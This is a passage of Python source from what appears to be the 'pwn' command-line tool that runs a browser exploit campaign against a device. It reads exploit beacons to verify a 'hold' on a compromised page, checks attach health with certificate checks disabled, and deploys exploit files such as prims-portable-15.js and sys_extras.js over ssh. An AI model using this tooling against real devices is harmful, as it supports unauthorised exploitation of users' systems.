    for name, payload in _drv_rows(beacons):
        if name == "holdprobe":
            rep["hold"] = {"payload": payload}
        elif name == "cap":
            rep["cap"] = {"payload": payload}
    rep["eval_sock"] = find_eval_sock(data_dir)
    runs = os.path.join(data_dir, "runs")
    try:
        names = [(os.stat(os.path.join(runs, n)).st_mtime, n)
                 for n in os.listdir(runs)]
        if names:
            rep["newest_run"] = sorted(names)[-1][1]
    except OSError:
        pass
    if rep["hold"] is None and rep["newest_run"]:
        rep["hold_noprobe"] = hold_from_runlog(
            os.path.join(runs, rep["newest_run"]))
    if rep["newest_run"]:
        for name in ("gates.json", "attempt.json"):
            p = os.path.join(runs, rep["newest_run"], name)
            try:
                with open(p, "r", encoding="utf-8") as fh:
                    j = json.load(fh)
                if not isinstance(j, dict):
                    continue
                g = j.get("gates") if isinstance(j.get("gates"), dict) else j
                if "install_ok" in g or "all_ok" in g:
                    rep["gates"] = g
                    break
            except (OSError, ValueError):
                continue
    try:
        import pwn_phase as _rp
        ph = _rp.read_phase(os.path.join(data_dir, "state", "phase.json"))
        if ph and ph.get("page_state"):
            rep["page"] = {"state": ph.get("page_state"),
                           "reloads": ph.get("page_reloads"),
                           "hb": ph.get("hb")}
    except Exception:
        pass
    try:
        with open(os.path.join(data_dir, "state", RECOVERY_STATE_NAME), "r",
                  encoding="utf-8") as fh:
            rep["recovery"] = json.load(fh)
    except (OSError, ValueError):
        rep["recovery"] = None
    rep["proof"] = hold_read_marker(data_dir)
    rep["recovery_marker"] = bool(rep["proof"])
    try:
        rep["telemetry"] = _local_status_telemetry(data_dir, rep)
    except Exception:
        rep["telemetry"] = {}
    return rep


def _local_status_telemetry(data_dir, rep):
    """Read-only local reload/probe/crash summary for ./pwn status --json."""
    run = rep.get("newest_run") or ""
    out = {"run": run, "page_gets": 0, "reloads": 0, "last_event": "",
           "crash_classes": {}, "probeD": "", "probe": None,
           "probe_history": []}
    rc = rep.get("recovery")
    if isinstance(rc, dict):
        out["probeD"] = rc.get("probeD") or ""
        out["probe"] = rc.get("probe")
        out["probe_history"] = list(rc.get("probe_history") or [])
    # Newest run by timestamp: the latest verified FQ epoch, else the run dir.
    since = 0.0
    if isinstance(rc, dict) and rc.get("epoch") is not None:
        try:
            since = float(rc.get("epoch"))
        except (TypeError, ValueError):
            since = 0.0
    if not since and run:
        try:
            since = os.stat(os.path.join(data_dir, "runs", run)).st_mtime
        except OSError:
            since = 0.0
    try:
        rows = []
        with open(os.path.join(data_dir, "w18-events.jsonl"), "r",
                  encoding="utf-8", errors="replace") as fh:
            for line in fh:
                try:
                    row = json.loads(line)
                except ValueError:
                    continue
                if row.get("kind") != "req":
                    continue
                p = str(row.get("path") or "")
                if not p.endswith(".html"):
                    continue
                ts = _ts_epoch(row.get("ts") or "")
                if since and ts is not None and ts < since:
                    continue
                rows.append(row)
        out["page_gets"] = len(rows)
        out["reloads"] = max(0, len(rows) - 1)
    except OSError:
        pass
    if run:
        try:
            cr = os.path.join(data_dir, "runs", run, "crash-receipt.json")
            with open(cr, "r", encoding="utf-8") as fh:
                c = json.load(fh)
            classes = dict(c.get("classes") or {})
            for pull in c.get("pulls") or []:
                for k, v in (pull.get("classes") or {}).items():
                    classes[k] = classes.get(k, 0) + int(v)
            if not classes and c.get("new"):
                try:
                    import pwn_supervisor as _sup
                    classes = _sup.classify_receipts(c.get("new") or [])
                except Exception:
                    classes = {}
            out["crash_classes"] = classes
        except (OSError, ValueError):
            pass
    try:
        with open(os.path.join(data_dir, "beacons.log"), "r",
                  encoding="utf-8", errors="replace") as fh:
            tail = fh.readlines()[-200:]
        if tail:
            out["last_event"] = tail[-1].strip()[:200]
    except OSError:
        pass
    return out


def cmd_status(fg, argv, prog="status"):
    p = _base(prog, "local status of the campaign (no device calls)")
    p.add_argument("--json", action="store_true")
    ns = p.parse_args(argv)
    data = _data_dir(fg, ns)
    rep = status_report(data)
    if ns.json:
        print(json.dumps(rep, sort_keys=True))
        return 0
    print("pwn pid:      %s (%s)"
          % (rep["pwn_pid"] if rep["pwn_pid"] is not None else "none",
             "alive" if rep["pwn_alive"] else "not running"))
    print("boot lock:    %s"
          % (json.dumps(rep["lock"], sort_keys=True)
             if rep["lock"] else "none"))
    h = rep["hold"]
    print("hold probe:   %s"
          % (h["payload"] if h else "none"))
    hn = rep.get("hold_noprobe")
    if hn:
        print("no-probe hold: run=%s %s" % (hn["run"], hn["payload"]))
    pg = rep.get("page")
    if pg:
        print("page state:   %s reloads=%s hb=%s"
              % (pg.get("state"), pg.get("reloads"), pg.get("hb") or "-"))
    g = rep.get("gates")
    if g:
        print("gates:        install=%s selftest=%s phasec=%s all_ok=%s"
              % (g.get("install_ok"), g.get("selftest_ok"),
                 g.get("phasec_ok"), g.get("all_ok")))
    c = rep["cap"]
    print("cap beacon:   %s"
          % (c["payload"][:240] if c else "none"))
    print("eval socket:  %s" % (rep["eval_sock"] or "none"))
    print("newest run:   %s" % (rep["newest_run"] or "none"))
    if rep.get("recovery"):
        rc = rep["recovery"]
        print("recovery:     state=%s verdict=%s pass=%s probeD=%s"
              % (rc.get("state"), rc.get("verdict"), rc.get("pass", "-"),
                 rc.get("probeD") or "none"))
        prb = rc.get("probe") or {}
        if prb:
            print("probeD:       phase=%s verdict=%s D=%s boot=%s"
                  % (prb.get("phase"), prb.get("verdict"),
                     prb.get("D") or "none", prb.get("boot") or "?"))
    if rep.get("proof"):
        pr = rep["proof"]
        print("hold proof:   level=%s ok=%s"
              % (pr.get("verified_level"), pr.get("ok")))
    tel = rep.get("telemetry") or {}
    if tel.get("reloads"):
        print("reloads:      %s" % tel.get("reloads"))
    return 0


def cmd_hold(fg, argv):
    return cmd_status(fg, argv, prog="hold")


# ------------------------------------------------------------ hold proof
def _beacon_rows(beacons_path):
    """All parsed beacon rows from beacons.log (no tag scoping)."""
    import pwn_preflight as pf
    rows = []
    try:
        with open(beacons_path, "r", encoding="utf-8", errors="replace") as fh:
            for line in fh:
                ev = pf.parse_beacon_line(line)
                if ev is not None and ev.get("stage"):
                    rows.append(ev)
    except OSError:
        pass
    return rows


def _newest_run_dir(data_dir):
    runs = os.path.join(data_dir, "runs")
    cands = []
    try:
        for name in os.listdir(runs):
            p = os.path.join(runs, name)
            if os.path.isdir(p):
                cands.append((os.stat(p).st_mtime, p))
    except OSError:
        return ""
    return sorted(cands)[-1][1] if cands else ""


def _true(v):
    return v is True or str(v).strip().lower() in ("true", "1", "yes")


def _nonzero(v):
    s = str(v if v is not None else "").strip().lower()
    if not s or s in ("0", "0x0", "null", "none"):
        return False
    try:
        return int(s, 16 if s.startswith("0x") else 10) != 0
    except ValueError:
        return False


def _proof_defuse(rows):
    last = None
    for ev in rows:
        if ev.get("stage") == "defuse":
            last = ev
    if last is None:
        return False, {"present": False, "reason": "no defuse beacon"}
    try:
        fields, truncated, _raw = parse_defuse(
            urllib.parse.unquote(last.get("raw") or ""))
    except Exception as exc:
        return False, {"present": True, "error": repr(exc)[:160]}
    if fields is None:
        return False, {"present": True, "error": "unparseable defuse"}
    verdict = judge_defuse(fields, truncated)
    return bool(verdict.get("all_clear")), {
        "present": True, "all_clear": verdict.get("all_clear"),
        "truncated": truncated, "census": verdict.get("census"),
        "checks": verdict.get("checks"),
        "fields": {k: fields.get(k) for k in
                   ("ds", "rt", "cleared", "rbf", "r28after", "mapafter",
                    "census", "why")}}


def _proof_chain_complete(rows):
    for ev in rows:
        st = ev.get("stage") or ""
        p = ev.get("payload") or {}
        if st in ("sum", "final", "chain", "chaincomplete"):
            return True, st
        if st == "nc/done" and _true(p.get("ok")):
            return True, st
    return False, ""


def _proof_eval_checks(eval_doc):
    d = eval_doc if isinstance(eval_doc, dict) else {}
    if isinstance(d.get("value"), str):
        try:
            d = json.loads(d["value"])
        except ValueError:
            pass
    if not isinstance(d, dict):
        d = {}
    sys_val = d.get("sys")
    pg_s = d.get("pgS")
    chain = d.get("chainCompleted") is True or d.get("hasChain") is True
    anchor = d.get("anchor")
    conn = d.get("connState")
    half = d.get("halfHash")
    half_ok = bool(half) or d.get("halfReady") is True or \
        d.get("halfHost") in ("object", "function")
    checks = {
        "window_sys": sys_val in ("object", "function") or bool(d.get("sysKeys")),
        "pg_S": _nonzero(pg_s),
        "chain_completed": bool(chain),
        "anchor_conn": (anchor not in (None, "", "null", "undefined")
                        or conn not in (None, "", "null", "undefined")),
        "halfboard": half_ok,
    }
    return checks, {
        "href": d.get("href"), "sys": sys_val, "sysKeys": d.get("sysKeys"),
        "pgG": d.get("pgG"), "pgS": pg_s, "anchor": anchor,
        "connState": conn, "chainCompleted": chain,
        "halfReady": d.get("halfReady"), "halfHash": half, "err": d.get("err")}


def _hold_proof_eval(rows, run_dir=None, eval_result=None,
                     require_eval=False, now=None):
    """Evaluate one beacon-row window as a hold proof (no slicing)."""
    stages = [ev.get("stage") or "" for ev in rows]
    gates = {"install": False, "selftest": False, "phasec": False}
    gate_payloads = {}
    d_value = ""
    fired = pool = False
    nofake = 0
    for ev in rows:
        st, p = ev.get("stage") or "", ev.get("payload") or {}
        if st == "D":
            d_value = str(p.get("D") or p.get("d") or "")
        elif st == "pl/install":
            gate_payloads["install"] = p
            if _true(p.get("ret")):
                gates["install"] = True
        elif st == "pl/selftest":
            gate_payloads["selftest"] = p
            if _true(p.get("ok")):
                gates["selftest"] = True
        elif st == "pl/phasec":
            gate_payloads["phasec"] = p
            if _true(p.get("ok")):
                gates["phasec"] = True
        elif st == "aftrigger" and _true(p.get("fired")):
            fired = True
        elif st == "pool":
            pool = True
        elif st == "nofake" or (st == "done"
                                and "no-fake" in (ev.get("text") or "")):
            nofake += 1
    defuse_ok, defuse_detail = _proof_defuse(rows)
    chain_ok, chain_src = _proof_chain_complete(rows)
    restored = any(st == "pl/restored" for st in stages)
    nc_done = any(st == "nc/done" for st in stages)
    budget = any(st == "budget" for st in stages)
    if run_dir:
        try:
            with open(os.path.join(run_dir, "gates.json"), "r",
                      encoding="utf-8") as fh:
                gj = json.load(fh)
            if isinstance(gj, dict):
                g = gj.get("gates") if isinstance(gj.get("gates"), dict) else gj
                for k, jk in (("install", "install_ok"),
                              ("selftest", "selftest_ok"),
                              ("phasec", "phasec_ok")):
                    if _true(g.get(jk)):
                        gates[k] = True
        except (OSError, ValueError):
            pass
    checks = {
        "gate_install": gates["install"],
        "gate_selftest": gates["selftest"],
        "gate_phasec": gates["phasec"],
        "pl_restored": restored,
        "nc_done": nc_done,
        "defuse_all_clear": defuse_ok,
        "budget": budget,
        "chain_complete": chain_ok,
        "trigger_fired": fired,
        "saw_pool": pool,
        "D_nonzero": _nonzero(d_value),
    }
    missing = [k for k in RECOVERY_REQUIRED if not checks.get(k)]
    script_verified = not missing
    eval_checks = None
    eval_detail = None
    eval_attempted = eval_result is not None
    eval_verified = False
    if eval_attempted:
        eval_checks, eval_detail = _proof_eval_checks(eval_result)
        eval_missing = [k for k in RECOVERY_EVAL_REQUIRED
                        if not eval_checks.get(k)]
        eval_verified = not eval_missing
    else:
        eval_missing = list(RECOVERY_EVAL_REQUIRED)
    if eval_attempted:
        ok = bool(script_verified and eval_verified)
    elif require_eval:
        ok = False
    else:
        ok = bool(script_verified)
    unverified = []
    if not eval_verified:
        unverified.extend(eval_missing)
    if not script_verified:
        unverified.extend(missing)
    return {
        "v": HOLD_PROOF_SCHEMA,
        "ok": ok,
        "script_verified": script_verified,
        "eval_verified": eval_verified,
        "eval_attempted": eval_attempted,
        "require_eval": bool(require_eval),
        "verified_level": ("eval-verified" if ok and eval_verified else
                           ("script-verified" if ok else "unverified")),
        "at": time.strftime("%Y-%m-%dT%H:%M:%SZ",
                            time.gmtime(now if now is not None
                                        else time.time())),
        "checks": checks,
        "missing": missing,
        "eval_checks": eval_checks,
        "eval_missing": eval_missing if not eval_verified else [],
        "unverified": unverified,
        "gates": gates,
        "gate_payloads": gate_payloads,
        "defuse": defuse_detail,
        "chain_complete_source": chain_src,
        "D": d_value,
        "stages": stages,
        "beacons": len(rows),
        "eval": eval_detail,
        "nofake_count": nofake,
    }



def _hold_proof_nofake_after(rows):
    """True if a later document load emitted a parent nofake/done no-fake."""
    for ev in rows:
        st = ev.get("stage") or ""
        if st == "nofake":
            return True
        if st == "done" and "no-fake" in (ev.get("text") or ""):
            return True
    return False


def hold_proof_from_rows(rows, run_dir=None, eval_result=None,
                         require_eval=False, now=None):
    """Fail-closed hold proof from parsed beacon rows (read-only).

    A chain that completed globally counts even if a later pool/probe from
    the current page sits after its gates; but a later parent nofake/no-fake
    reload still invalidates a stale proof.  Try the trailing document window
    first, then earlier probe/pool windows, then the untrimmed window.
    """
    starts = [i for i, ev in enumerate(rows)
              if (ev.get("stage") or "") in ("probe", "pool")]
    candidates = ([rows[i:] for i in reversed(starts)]
                  if starts else [rows])
    fallback = None
    for cand in candidates:
        proof = _hold_proof_eval(
            cand, run_dir=run_dir, eval_result=eval_result,
            require_eval=require_eval, now=now)
        if fallback is None:
            fallback = proof
        if proof.get("ok") and not _hold_proof_nofake_after(cand):
            return proof
    return fallback if fallback is not None else _hold_proof_eval(
        [], run_dir=run_dir, eval_result=eval_result,
        require_eval=require_eval, now=now)

def hold_eval_socket(sock, timeout=10.0):
    rep = eval_one(sock, RECOVERY_EVAL_EXPR, timeout=timeout, req_id=1)
    if not isinstance(rep, dict) or not rep.get("ok"):
        return {"ok": False, "err": (rep or {}).get("err", "eval failed"),
                "raw": rep}
    val = rep.get("v")
    if isinstance(val, str):
        try:
            val = json.loads(val)
        except ValueError:
            pass
    return val if isinstance(val, dict) else {"value": val}


def hold_marker_path(data_dir):
    return os.path.join(data_dir, "state", HOLD_MARKER_NAME)


def hold_marker_text_path(data_dir):
    return os.path.join(data_dir, "state", HOLD_MARKER_TEXT_NAME)


def hold_read_marker(data_dir):
    try:
        with open(hold_marker_path(data_dir), "r", encoding="utf-8") as fh:
            doc = json.load(fh)
    except (OSError, ValueError):
        return None
    if not isinstance(doc, dict) or doc.get("v") != HOLD_PROOF_SCHEMA:
        return None
    return doc


def hold_write_marker(data_dir, proof, url="", boot="", session="",
                      epoch=None, verified=None):
    """Write the structured marker ONLY after a passing proof (fail closed)."""
    if not isinstance(proof, dict) or not proof.get("ok"):
        return False
    ep = epoch if epoch is not None else proof.get("epoch")
    ver = verified if verified is not None else proof.get(
        "verified", bool(proof.get("ok")))
    doc = {
        "v": HOLD_PROOF_SCHEMA,
        "url": url or "",
        "boot": boot or "",
        "session": session or "",
        "epoch": ep,
        "verified": bool(ver),
        "at": proof.get("at") or time.strftime("%Y-%m-%dT%H:%M:%SZ",
                                               time.gmtime()),
        "verified_level": proof.get("verified_level"),
        "script_verified": bool(proof.get("script_verified")),
        "eval_verified": bool(proof.get("eval_verified")),
        "eval_attempted": bool(proof.get("eval_attempted")),
        "unverified": list(proof.get("unverified") or []),
        "checks": proof.get("checks") or {},
        "missing": proof.get("missing") or [],
        "gates": proof.get("gates") or {},
        "defuse": proof.get("defuse") or {},
        "proof": proof,
    }
    try:
        os.makedirs(os.path.join(data_dir, "state"), exist_ok=True)
        path = hold_marker_path(data_dir)
        tmp = path + ".tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(doc, fh, sort_keys=True, indent=2)
        os.replace(tmp, path)
        txt = hold_marker_text_path(data_dir)
        tmp2 = txt + ".tmp"
        with open(tmp2, "w", encoding="utf-8") as fh:
            fh.write("url=%s boot=%s at=%s level=%s\n"
                     % (doc["url"], doc["boot"], doc["at"],
                        doc["verified_level"]))
        os.replace(tmp2, txt)
        return True
    except OSError:
        return False


def hold_remove_marker(data_dir):
    for p in (hold_marker_path(data_dir), hold_marker_text_path(data_dir)):
        try:
            os.unlink(p)
        except OSError:
            pass


def _epoch_num(v):
    if isinstance(v, (int, float)):
        return float(v)
    s = str(v or "").strip()
    if not s:
        return None
    try:
        return float(s)
    except ValueError:
        pass
    try:
        return float(calendar.timegm(time.strptime(
            s[:19], "%Y-%m-%dT%H:%M:%S")))
    except (ValueError, TypeError):
        return None


def _filter_rows_from_epoch(rows, epoch):
    """Keep rows from the verified epoch onward (proof boundary).

    Timestamp-less or malformed rows stay visible: legacy/test beacon fixtures
    omit timestamps, and a row we cannot place must never be silently hidden.
    An unparseable/missing epoch disables the filter (fail open to existing
    behaviour rather than dropping all evidence).
    """
    ep = _epoch_num(epoch)
    if ep is None:
        return list(rows or [])
    out = []
    for ev in rows or []:
        if not isinstance(ev, dict):
            out.append(ev)
            continue
        ts = _epoch_num(ev.get("ts"))
        if ts is None or ts >= ep:
            out.append(ev)
    return out


def _recover_reload_retries():
    """Bounded acquisition reload tolerance; default 0 = fail fast.

    Non-numeric/negative env values degrade to 0 rather than raising.
    """
    raw = os.environ.get("W18_RECOVER_RELOAD_RETRIES")
    if raw is None or not str(raw).strip():
        return 0
    try:
        return max(0, int(float(str(raw).strip())))
    except (TypeError, ValueError):
        return 0


def hold_reconcile_marker(data_dir, marker, wc_pids=None, now=None,
                          fresh_s=120.0):
    """Decide what to do with an existing structured hold marker.

    Release automatically ONLY on strong death evidence: the marker has a
    verified epoch, WebContent is independently confirmed zero, and there
    are no fresh beacons for that epoch.  Anything else blocks for the
    operator.  This function never kills, navigates or mutates a page; the
    caller removes the marker only on an explicit 'release' decision.
    """
    if not marker:
        return {"action": "none", "reason": "no-marker"}
    ep = _epoch_num(marker.get("epoch"))
    if ep is None or not marker.get("verified"):
        return {"action": "block", "reason": "marker-missing-verified-epoch"}
    if wc_pids is None:
        return {"action": "block", "reason": "no-webcontent-evidence"}
    if isinstance(wc_pids, str):
        try:
            wp = json.loads(wc_pids)
            if isinstance(wp, list):
                n_wc = len(wp)
            else:
                n_wc = len(re.findall(r'"pid"\s*:', wc_pids))
        except ValueError:
            n_wc = len(re.findall(r'"pid"\s*:', wc_pids))
    else:
        try:
            n_wc = len(list(wc_pids))
        except TypeError:
            n_wc = int(wc_pids or 0)
    if n_wc > 0:
        return {"action": "block", "reason": "webcontent-live",
                "wc_pids": n_wc}
    now = time.time() if now is None else float(now)
    latest = None
    try:
        path = os.path.join(data_dir, "beacons.log")
        with open(path, "r", encoding="utf-8", errors="replace") as fh:
            for ln in fh:
                f = ln.split(" ", 1)
                ts = None
                try:
                    ts = calendar.timegm(
                        time.strptime(f[0][:19], "%Y-%m-%dT%H:%M:%S"))
                except (ValueError, TypeError):
                    ts = None
                if ts is not None and (latest is None or ts > latest):
                    latest = ts
    except OSError:
        latest = None
    fresh = bool(latest is not None and latest >= ep
                 and (now - latest) <= fresh_s)
    if fresh:
        return {"action": "block", "reason": "fresh-beacons-for-epoch",
                "marker_epoch": marker.get("epoch"),
                "latest_beacon": latest}
    return {"action": "release",
            "reason": "no-live-webcontent-and-no-fresh-beacons",
            "marker_epoch": marker.get("epoch"), "latest_beacon": latest}


def hold_verify(data_dir, eval_sock=None, require_eval=False,
                eval_fn=None, now=None, beacons_file=None, run_dir=None):
    beacons = beacons_file or os.path.join(data_dir, "beacons.log")
    rows = _beacon_rows(beacons)
    eval_result = None
    eval_err = None
    if eval_fn is not None:
        try:
            eval_result = eval_fn()
        except Exception as exc:
            eval_err = repr(exc)[:200]
            eval_result = {"ok": False, "err": eval_err}
    elif eval_sock:
        try:
            eval_result = hold_eval_socket(eval_sock)
        except Exception as exc:
            eval_err = repr(exc)[:200]
            eval_result = {"ok": False, "err": eval_err}
    rd = run_dir if run_dir is not None else _newest_run_dir(data_dir)
    proof = hold_proof_from_rows(
        rows, run_dir=rd,
        eval_result=eval_result, require_eval=require_eval, now=now)
    if eval_err:
        proof["eval_error"] = eval_err
    return proof


def cmd_holdcheck(fg, argv):
    p = argparse.ArgumentParser(
        prog="pwn holdcheck",
        description="read-only post-HOLD proof from beacons/gates/defuse "
                    "(never reloads or mutates the held page)")
    p.add_argument("--data", default=None, help="data tree (W18_DATA)")
    p.add_argument("--file", default=None, help="beacons.log override")
    p.add_argument("--eval", action="store_true",
                   help="also run the documented read-only eval expression "
                        "through the existing eval socket")
    p.add_argument("--eval-sock", default=None, help="ctl.sock path")
    p.add_argument("--require-eval", action="store_true",
                   help="fail unless the read-only eval also passes")
    p.add_argument("--json", action="store_true")
    p.add_argument("--marker", action="store_true",
                   help="write the structured marker on a passing proof")
    ns = p.parse_args(argv)
    data = _data_dir(fg, ns)
    beacons = ns.file or os.path.join(data, "beacons.log")
    eval_result = None
    sock = ns.eval_sock
    if (ns.eval or ns.require_eval) and not sock:
        sock = find_eval_sock(data)
    if ns.eval or ns.require_eval:
        if not sock or not os.path.exists(sock):
            eval_result = {"ok": False, "err": "no eval socket"}
        else:
            try:
                eval_result = hold_eval_socket(sock)
            except Exception as exc:
                eval_result = {"ok": False, "err": repr(exc)[:200]}
    proof = hold_verify(
        data, eval_sock=None, require_eval=bool(ns.require_eval),
        beacons_file=beacons,
        run_dir=_newest_run_dir(data))
    if eval_result is not None:
        # re-evaluate with the explicit socket/eval result
        proof = hold_proof_from_rows(
            _beacon_rows(beacons), run_dir=_newest_run_dir(data),
            eval_result=eval_result, require_eval=bool(ns.require_eval))
    if ns.marker and proof.get("ok"):
        hold_write_marker(data, proof)
    if ns.json:
        print(json.dumps(proof, sort_keys=True))
    else:
        print("HOLDCHECK level=%s ok=%s script=%s eval=%s"
              % (proof["verified_level"], proof["ok"],
                 proof["script_verified"], proof["eval_verified"]))
        if proof.get("missing"):
            print("missing:", ",".join(proof["missing"]))
        if proof.get("unverified"):
            print("unverified:", ",".join(proof["unverified"]))
        print("defuse:", json.dumps(proof.get("defuse", {}), sort_keys=True))
    return 0 if proof.get("ok") else 1


# ---------------------------------------------------- attach health/config
def parse_attach_base(base_url):
    """Validate an attach origin; never guesses a host or port."""
    s = (base_url or "").strip().rstrip("/")
    if not s:
        return None
    try:
        pu = urllib.parse.urlsplit(s)
        if pu.scheme not in ("http", "https") or not pu.hostname:
            return None
        return {"base": s, "scheme": pu.scheme, "host": pu.hostname,
                "port": int(pu.port or (443 if pu.scheme == "https" else 80)),
                "route": ("mdns" if pu.hostname.endswith(".local") else
                          ("ip" if re.match(r"^[0-9.]+$", pu.hostname)
                           else "hostname"))}
    except ValueError:
        return None


def cert_matches_host(cert_dict, host):
    """Pure SAN/CN check for a decoded cert dict (no key access)."""
    host = (host or "").strip().lower()
    if not host or not isinstance(cert_dict, dict):
        return False
    sans = []
    for rdn in cert_dict.get("subjectAltName") or ():
        try:
            kind, val = rdn[0], rdn[1]
        except Exception:
            continue
        if kind == "DNS":
            sans.append(str(val).lower())
        elif kind == "IP Address" and val == host:
            return True
    for pat in sans:
        if pat == host:
            return True
        if pat.startswith("*.") and host.endswith(pat[1:]) and \
                host.count(".") == pat.count("."):
            return True
    for rdn in cert_dict.get("subject") or ():
        for item in rdn:
            if item and item[0] == "commonName":
                cn = str(item[1]).lower()
                if cn == host:
                    return True
                if cn.startswith("*.") and host.endswith(cn[1:]) and \
                        host.count(".") == cn.count("."):
                    return True
    return False


def derive_attach_base(cfg=None, port=None, suffix=None):
    """Derive the persistent server origin for the current USB link-local.

    Mirrors the server's own boringfail derivation: preferred local IPv4
    (``server.local_ipv4s()[0]``, USB/169.254 first), the same suffix rules
    (explicit suffix, W18_BORINGFAIL_SUFFIX, cfg, default), and the requested
    port (CLI --port/W18_PORT or 8443).  Returns ``https://<host>:<port>`` or
    None when no usable non-loopback IPv4 / valid suffix can be derived.
    """
    try:
        import server as _srv
        import boringfail as _bf
        raw = suffix
        if raw is None or not str(raw).strip():
            raw = (os.environ.get("W18_BORINGFAIL_SUFFIX") or "").strip()
        if (not raw or not str(raw).strip()) and cfg is not None:
            raw = str(getattr(cfg, "boringfail_suffix", "") or "").strip()
        if not raw or not str(raw).strip():
            raw = _srv.boringfail_suffix()
        suf = _bf.normalize_suffix(str(raw).strip())
        ips = _srv.local_ipv4s()
        ip = str(ips[0]).strip() if ips else ""
        if not ip or ip.startswith("127.") or ip == "0.0.0.0":
            return None
        host = _bf.host_for_ipv4(ip, suf)
        if port is None or str(port).strip() == "":
            env_port = (os.environ.get("W18_PORT") or "").strip()
            cfg_port = getattr(cfg, "port", None) if cfg is not None else None
            cfg_explicit = getattr(cfg, "port_explicit", None) \
                if cfg is not None else None
            if env_port:
                port = int(env_port)
            elif cfg_port and (cfg_explicit is None or cfg_explicit):
                port = int(cfg_port)
            else:
                port = 8443
        port = int(port)
        if port < 1 or port > 65535:
            return None
        return "https://%s:%d" % (host, port)
    except Exception:
        return None


def check_attach_health(base_url, timeout=5.0):
    """Read-only GET /status + /params?json=1; no secrets returned."""
    parsed = parse_attach_base(base_url)
    listener = {"port": None, "scheme": None, "tls_mode": None,
                "public_host": None}
    out = {"ok": False, "base": (base_url or "").rstrip("/"),
           "parsed": parsed, "status": None, "has_levers": False,
           "error": "", "telemetry_keys": [], "listener": listener}
    if not parsed:
        out["error"] = "invalid attach URL"
        return out
    ctx = None
    if parsed["scheme"] == "https":
        ctx = ssl._create_unverified_context()
    try:
        with urllib.request.urlopen(parsed["base"] + "/status",
                                    timeout=timeout, context=ctx) as r:
            out["status"] = r.status
            body = r.read().decode("utf-8", "replace")
        doc = json.loads(body)
        if isinstance(doc, dict):
            out["telemetry_keys"] = sorted(doc.keys())
            out["boot_mode"] = doc.get("boot_mode")
            out["stage"] = doc.get("stage")
            raw_listener = doc.get("listener")
            if isinstance(raw_listener, dict):
                for key in ("port", "scheme", "tls_mode", "public_host"):
                    listener[key] = raw_listener.get(key)
        with urllib.request.urlopen(parsed["base"] + "/params?json=1",
                                    timeout=timeout, context=ctx) as r2:
            pdoc = json.loads(r2.read().decode("utf-8", "replace"))
        out["has_levers"] = bool(isinstance(pdoc, dict)
                                 and pdoc.get("levers"))
        out["ok"] = out["status"] == 200 and out["has_levers"]
        if not out["ok"] and not out["error"]:
            out["error"] = "status/params missing levers"
    except Exception as exc:
        out["error"] = repr(exc)[:200]
    return out


# ----------------------------------------------------- deploy / hash check
DEPLOY_FILES = (
    "pwn", "pwn_cli.py", "pwn_preflight.py", "pwn_reroll.py",
    "pwn_foreground.py", "pwn_backend_air.py", "pwn_supervisor.py",
    "pwn_driver.py", "pwn_pagestate.py", "pwn_phase.py", "pwn_stream.py",
    "server.py", "boringfail.py", "boringfail_embedded.py",
    "w18-gcquiet4-gck-quiet2-pq.html",
    "chainframe.html", "nc-native.js", "prims-portable-15.js",
    "tools/halfboard_inject.js", "tools/filebrowser.html",
    "native-call/sys_extras.js",
)


def _sha256_file(path):
    h = hashlib.sha256()
    with open(path, "rb") as fh:
        for chunk in iter(lambda: fh.read(1 << 20), b""):
            h.update(chunk)
    return h.hexdigest()


def parse_hash_output(text):
    """`<hex>  <path>` (shasum/sha256sum) -> {path: hex}; tolerant."""
    out = {}
    for line in (text or "").splitlines():
        line = line.strip()
        if not line:
            continue
        m = re.match(r"^([0-9a-fA-F]{64})\s+\*?(.+)$", line)
        if m:
            out[m.group(2).strip()] = m.group(1).lower()
    return out


def compare_hashes(local_hashes, remote_hashes):
    missing = [f for f in local_hashes if f not in remote_hashes]
    mismatch = [f for f in local_hashes
                if f in remote_hashes
                and local_hashes[f] != remote_hashes[f]]
    ok = not missing and not mismatch
    return {"ok": ok, "missing": sorted(missing),
            "mismatch": sorted(mismatch),
            "checked": len(local_hashes)}


def _default_runner(argv, timeout=120):
    try:
        p = subprocess.run(argv, capture_output=True, text=True,
                           timeout=timeout, check=False)
        return p.returncode, p.stdout or "", p.stderr or ""
    except Exception as exc:
        return 127, "", repr(exc)


def _remote_quote(root, rel):
    import shlex
    if str(root).startswith("/"):
        return shlex.quote(str(root).rstrip("/") + "/" + rel)
    return '"$HOME"/' + shlex.quote(str(root).strip("/") + "/" + rel)


def _remote_cd(root):
    if str(root).startswith("/"):
        return "cd " + _remote_quote(root, ".").rstrip("/.")
    return 'cd "$HOME"/' + str(root).strip("/")


def deploy_check(host, remote_root, local_root, files=None, runner=None,
                 deploy=False, dry_run=False, stamp=None):
    """Hash-check or backup+copy+verify tracked files on Air (no git ops)."""
    files = list(files or DEPLOY_FILES)
    runner = runner or _default_runner
    stamp = stamp or time.strftime("%Y%m%dT%H%M%SZ", time.gmtime())
    local = {}
    for rel in files:
        p = os.path.join(local_root, rel)
        if not os.path.isfile(p):
            return {"ok": False, "error": "local file missing: %s" % rel,
                    "commands": []}
        local[rel] = _sha256_file(p)
    commands = []
    # read-only remote hash check: run shasum from inside the remote root
    import shlex
    cd = _remote_cd(remote_root)
    names = " ".join(shlex.quote(f) for f in files)
    remote_cmd = "%s && shasum -a 256 -- %s" % (cd, names)
    argv = ["ssh", host, remote_cmd]
    commands.append(argv)
    rc, out, err = runner(argv)
    if rc != 0:
        return {"ok": False, "error": "remote hash check rc=%s %s"
                % (rc, (err or out).strip()[:200]),
                "commands": commands, "local": local}
    remote = parse_hash_output(out)
    # shasum output paths may be prefixed; normalize basenames/relpaths
    norm = {}
    for k, v in remote.items():
        kk = k.lstrip("./")
        norm[kk] = v
        if kk.startswith(str(remote_root).strip("/") + "/"):
            norm[kk[len(str(remote_root).strip("/")) + 1:]] = v
    cmp_res = compare_hashes(local, norm)
    result = {"ok": cmp_res["ok"], "checked": cmp_res["checked"],
              "missing": cmp_res["missing"], "mismatch": cmp_res["mismatch"],
              "local": local, "remote": norm, "commands": commands,
              "host": host, "remote_root": remote_root, "deploy": bool(deploy)}
    if not deploy or dry_run:
        if dry_run and deploy:
            result["plan"] = [
                {"file": f, "sha256": local[f], "backup":
                 f + ".bak-" + stamp} for f in files]
        return result
    # explicit deploy: backup existing remote file, copy, verify sha256 match
    deployed = []
    failed = []
    for rel in files:
        target_rel = str(remote_root).rstrip("/") + "/" + rel
        target_arg = target_rel if str(remote_root).startswith("/") \
            else target_rel
        backup_rel = target_rel + ".bak-" + stamp
        # mkdir parent
        parent = os.path.dirname(target_rel)
